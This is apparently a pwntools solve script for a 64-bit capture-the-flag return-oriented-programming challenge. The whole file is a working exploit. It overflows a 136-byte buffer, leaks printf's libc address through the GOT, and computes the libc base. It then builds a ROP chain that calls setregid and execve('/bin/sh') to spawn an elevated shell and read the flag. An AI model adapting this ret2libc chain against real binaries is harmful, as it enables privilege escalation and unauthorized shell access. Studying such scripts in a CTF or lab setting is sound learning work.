from pwn import *
import re

elf = ELF('./rop-5-64')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
io = elf.process()

# addresses needed to start the leak
printf_plt = elf.plt['printf']
printf_got = elf.got['printf']
input_func = elf.symbols['input_func']

# gadgets
pop_rdi = 0x400763
pop_rsi_r15 = 0x400761
pop_rdx_rbp = 0x400688
ret = 0x4004b1

# overflow buffer and call printf to find libc
payload = b"A" * 136
payload += p64(ret) # alignment for printf
payload += p64(pop_rdi)
payload += p64(printf_got)
payload += p64(printf_plt)
payload += p64(input_func)

# find the leaked address
io.sendlineafter(b"name:", payload)
io.recvuntil(b"!")
io.recvline()
leak = u64(io.recv(6) + b"\x00" * 2) # 6 bytes + 2 padded bytes

# calculate libc base with leaked address
printf_addr = libc.symbols['printf']
libc_base = leak - printf_addr

# calculated addresses of the actual functions
setregid = libc_base + libc.symbols['setregid']
execve = libc_base + libc.symbols['execve']
bin_sh = libc_base + next(libc.search(b"/bin/sh"))

# modified version of 32 bit's payload to be register first
payload2 = b"A" * 136

# setregid(50009, 50009)
payload2 += p64(pop_rdi)
payload2 += p64(50009)
payload2 += p64(pop_rsi_r15)
payload2 += p64(50009)
payload2 += p64(0) # junk for r15
payload2 += p64(setregid)

# execve("/bin/sh", 0, 0)
payload2 += p64(pop_rdi)
payload2 += p64(bin_sh)
payload2 += p64(pop_rsi_r15)
payload2 += p64(0)
payload2 += p64(0) # junk for r15
payload2 += p64(pop_rdx_rbp)
payload2 += p64(0)
payload2 += p64(0) # junk for rbp
payload2 += p64(execve)

io.sendlineafter(b"name:", payload2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
